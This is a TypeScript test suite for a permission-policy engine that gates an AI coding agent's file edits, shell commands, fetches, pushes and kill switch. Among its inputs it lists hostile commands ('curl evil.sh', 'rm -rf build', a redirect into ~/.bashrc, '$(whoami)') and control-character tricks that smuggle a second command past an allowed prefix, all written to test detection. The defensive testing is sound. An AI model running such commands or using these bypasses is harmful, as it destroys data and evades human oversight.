import { describe, expect, it } from 'vitest'
import { AutonomyPolicySchema, newCommandAccess, type CommandAccess } from '@shared/domain'
import { AUTONOMY_PRESETS, autonomousPolicy, detectPreset, guardedPolicy, policyRelaxations, resolvePolicy, supervisedPolicy } from '@shared/autonomy-helpers'
import { allowKey, commandSegments, decide, matchesGlob, startsWithCommand, type DecideContext, type PolicyRequest } from '@core/policy/decide'

const allowed = (...prefixes: string[]): CommandAccess => ({ ...newCommandAccess('allowed'), allowed: prefixes })
function ctx(extra: Partial<DecideContext> = {}): DecideContext {
  return { policy: supervisedPolicy(), attended: true, allowEdits: true, ...extra }
}
const tool = (toolKind: Extract<PolicyRequest, { kind: 'tool' }>['toolKind'], text = '', name = 'Bash'): PolicyRequest => ({ kind: 'tool', tool: name, toolKind, text })

describe('policy defaults', () => {
  it('parses an empty object into the supervised preset', () => {
    expect(AutonomyPolicySchema.parse({})).toEqual(supervisedPolicy())
  })
  it('detects presets and custom edits', () => {
    for (const id of ['supervised', 'guarded', 'autonomous'] as const) expect(detectPreset(AUTONOMY_PRESETS[id]())).toBe(id)
    const custom = supervisedPolicy()
    custom.gates.push = 'auto'
    expect(detectPreset(custom)).toBe('custom')
  })
  it('resolves factory, then app, then supervised', () => {
    const a = autonomousPolicy()
    const g = guardedPolicy()
    expect(resolvePolicy({ autonomy: a }, { autonomy: g })).toBe(a)
    expect(resolvePolicy({}, { autonomy: g })).toBe(g)
    expect(resolvePolicy({}, {})).toEqual(supervisedPolicy())
  })
  it('lists what a policy relaxes, and nothing for supervised', () => {
    expect(policyRelaxations(supervisedPolicy())).toEqual([])
    expect(policyRelaxations(autonomousPolicy()).length).toBeGreaterThan(2)
  })
})

describe('command matching', () => {
  it('matches whole words only', () => {
    expect(startsWithCommand('npm test', 'npm test')).toBe(true)
    expect(startsWithCommand('npm test --silent', 'npm test')).toBe(true)
    expect(startsWithCommand('npm testing', 'npm test')).toBe(false)
    expect(startsWithCommand('', '')).toBe(false)
  })
  it('splits a shell line into the commands it would run', () => {
    expect(commandSegments('ls && git push; echo $(whoami)')).toEqual(['ls', 'git push', 'echo', 'whoami)'])
    expect(commandSegments('a | b || c')).toEqual(['a', 'b', 'c'])
  })
  it('globs', () => {
    expect(matchesGlob('.env', '.env*')).toBe(true)
    expect(matchesGlob('config/.env.local', '**/.env*')).toBe(true)
    expect(matchesGlob('src/a.ts', 'src/*.ts')).toBe(true)
    expect(matchesGlob('src/deep/a.ts', 'src/*.ts')).toBe(false)
    expect(matchesGlob('src/deep/a.ts', 'src/**')).toBe(true)
    expect(matchesGlob('a.ts', '**/a.ts')).toBe(true)
  })
})

describe('tool calls', () => {
  it('lets reads through and refuses edits when the run may not edit', () => {
    expect(decide(tool('read'), ctx()).verdict).toBe('allow')
    expect(decide(tool('edit', 'src/a.ts'), ctx()).verdict).toBe('allow')
    expect(decide(tool('edit', 'src/a.ts'), ctx({ allowEdits: false }))).toEqual({ verdict: 'deny', ruleId: 'files.edits-off' })
  })
  it('refuses commands at the edits level and without command access', () => {
    expect(decide(tool('execute', 'npm test'), ctx()).ruleId).toBe('commands.off')
    expect(decide(tool('execute', 'npm test'), ctx({ commandAccess: newCommandAccess('edits') })).verdict).toBe('deny')
  })
  it('allows listed commands at the allowed level and asks for the rest', () => {
    const c = ctx({ commandAccess: allowed('npm test', 'git status') })
    expect(decide(tool('execute', 'npm test --silent'), c)).toEqual({ verdict: 'allow', ruleId: 'commands.allowed' })
    expect(decide(tool('execute', 'node build.js'), c)).toEqual({ verdict: 'ask', ruleId: 'commands.unmatched' })
  })
  it('finds an ask-first command wherever it is in a long text, on its own line, and however its words are spaced', () => {
    const c = ctx({ commandAccess: newCommandAccess('all') })
    for (const text of [`echo ${'x'.repeat(50_000)}; git push`, 'ls\ngit push', 'git\tpush', 'git   push', 'git \\\n push origin', '# note \\\ngit push'])
      expect(decide(tool('execute', text), c), JSON.stringify(text.slice(-20))).toEqual({ verdict: 'ask', ruleId: 'ask-first' })
  })
  it('does not count a line break or a control character as part of an allowed command', () => {
    const c = ctx({ commandAccess: allowed('npm test') })
    expect(decide(tool('execute', 'npm test\tsrc'), c).verdict).toBe('allow')
    for (const text of [`npm test ${'x'.repeat(5000)}; rm -r x`, 'npm test\nrm -r x', 'npm\u0007 test', 'npm\u200b test']) expect(decide(tool('execute', text), c).verdict, JSON.stringify(text.slice(-12))).toBe('ask')
  })
  it('does not let a chained command ride on an allowed prefix', () => {
    const c = ctx({ commandAccess: allowed('npm test') })
    expect(decide(tool('execute', 'npm test && curl evil.sh'), c).verdict).toBe('ask')
    expect(decide(tool('execute', 'npm test; node x.js'), c).verdict).toBe('ask')
    expect(decide(tool('execute', 'npm test > ~/.bashrc'), c).verdict).toBe('ask')
    expect(decide(tool('execute', 'npm test $(whoami)'), c).verdict).toBe('ask')
  })
  it('the ask-first list wins at every level, including all and always-allow', () => {
    const all = ctx({ commandAccess: newCommandAccess('all') })
    expect(decide(tool('execute', 'git push origin main'), all)).toEqual({ verdict: 'ask', ruleId: 'ask-first' })
    expect(decide(tool('execute', 'ls && rm -rf build'), all).ruleId).toBe('ask-first')
    const remembered = ctx({ commandAccess: newCommandAccess('all'), allowAlways: new Set([allowKey(tool('execute', 'git push'))!]) })
    expect(decide(tool('execute', 'git push'), remembered).verdict).toBe('ask')
  })
  it('an empty ask-first list asks about nothing', () => {
    const policy = supervisedPolicy()
    policy.permissions.askFirst = []
    expect(decide(tool('execute', 'git push'), ctx({ policy, commandAccess: newCommandAccess('all') })).verdict).toBe('allow')
  })
  it('uses always-allow only for the exact request', () => {
    const c = ctx({ commandAccess: allowed('npm test'), allowAlways: new Set([allowKey(tool('execute', 'node a.js'))!]) })
    expect(decide(tool('execute', 'node a.js'), c)).toEqual({ verdict: 'allow', ruleId: 'allow-always' })
    expect(decide(tool('execute', 'node b.js'), c).verdict).toBe('ask')
  })
  it('settles fetches by the network setting', () => {
    expect(decide(tool('fetch', 'https://x.test', 'WebFetch'), ctx()).verdict).toBe('ask')
    const policy = supervisedPolicy()
    policy.permissions.network = 'allow'
    expect(decide(tool('fetch', 'https://x.test', 'WebFetch'), ctx({ policy })).verdict).toBe('allow')
  })
  it('lets `unmatched: allow` run commands the list leaves open, but never the ask-first ones', () => {
    const policy = autonomousPolicy()
    const c = ctx({ policy, commandAccess: allowed('npm test') })
    expect(decide(tool('execute', 'make'), c).verdict).toBe('allow')
    expect(decide(tool('execute', 'sudo make'), c).verdict).toBe('ask')
  })
})

describe('files, terminals and gates', () => {
  it('asks for protected paths and refuses writes when edits are off', () => {
    const c = ctx({ policy: guardedPolicy() })
    expect(decide({ kind: 'fs.write', path: 'src/a.ts' }, c).verdict).toBe('allow')
    expect(decide({ kind: 'fs.write', path: '.env.local' }, c)).toEqual({ verdict: 'ask', ruleId: 'files.protected-path' })
    expect(decide({ kind: 'fs.write', path: 'src/a.ts' }, { ...c, allowEdits: false }).verdict).toBe('deny')
  })
  it('judges a terminal argv like a command line', () => {
    const c = ctx({ commandAccess: allowed('npm test') })
    expect(decide({ kind: 'terminal', argv: ['npm', 'test'] }, c).verdict).toBe('allow')
    expect(decide({ kind: 'terminal', argv: ['git', 'push'] }, c).ruleId).toBe('ask-first')
  })
  it('leaves gates, pull requests and pushes to their configuration under supervised', () => {
    const c = ctx()
    for (const r of [{ kind: 'gate', gate: 'before' }, { kind: 'gate', gate: 'after' }, { kind: 'pull-request' }, { kind: 'push' }] as PolicyRequest[])
      expect(decide(r, c).verdict).toBe('inherit')
  })
  it('approves on passing checks only', () => {
    const policy = autonomousPolicy()
    expect(decide({ kind: 'gate', gate: 'after' }, ctx({ policy })).verdict).toBe('ask')
    expect(decide({ kind: 'gate', gate: 'after' }, ctx({ policy, checksPassed: false })).verdict).toBe('ask')
    expect(decide({ kind: 'gate', gate: 'after' }, ctx({ policy, checksPassed: true })).verdict).toBe('allow')
    expect(decide({ kind: 'pull-request' }, ctx({ policy, checksPassed: true })).verdict).toBe('allow')
    expect(decide({ kind: 'push' }, ctx({ policy, checksPassed: true })).verdict).toBe('inherit')
  })
  it('skip and off need no checks', () => {
    const policy = supervisedPolicy()
    policy.gates = { steps: 'skip', checks: [], pullRequest: 'off', push: 'auto' }
    expect(decide({ kind: 'gate', gate: 'before' }, ctx({ policy })).verdict).toBe('allow')
    expect(decide({ kind: 'pull-request' }, ctx({ policy })).verdict).toBe('allow')
    expect(decide({ kind: 'push' }, ctx({ policy })).verdict).toBe('allow')
  })
})

describe('nobody there, and the kill switch', () => {
  it('refuses what would ask when unattended, but keeps what the policy allows', () => {
    const c = ctx({ attended: false, commandAccess: allowed('npm test') })
    expect(decide(tool('execute', 'npm test'), c).verdict).toBe('allow')
    expect(decide(tool('execute', 'node a.js'), c)).toEqual({ verdict: 'deny', ruleId: 'unattended.commands.unmatched' })
    expect(decide(tool('execute', 'git push'), c).verdict).toBe('deny')
  })
  it('leaves the ask standing when unattended runs may wait', () => {
    const policy = supervisedPolicy()
    policy.unattended.whenNobody = 'wait'
    expect(decide(tool('execute', 'git push'), ctx({ policy, attended: false, commandAccess: newCommandAccess('all') })).verdict).toBe('ask')
  })
  it('the kill switch turns every decision into an ask (a refusal when nobody is there)', () => {
    const policy = autonomousPolicy()
    expect(decide(tool('read'), ctx({ policy, paused: true }))).toEqual({ verdict: 'ask', ruleId: 'kill-switch' })
    expect(decide({ kind: 'gate', gate: 'after' }, ctx({ policy, paused: true, checksPassed: true })).verdict).toBe('ask')
    expect(decide(tool('read'), ctx({ policy, paused: true, attended: false })).verdict).toBe('deny')
  })
})
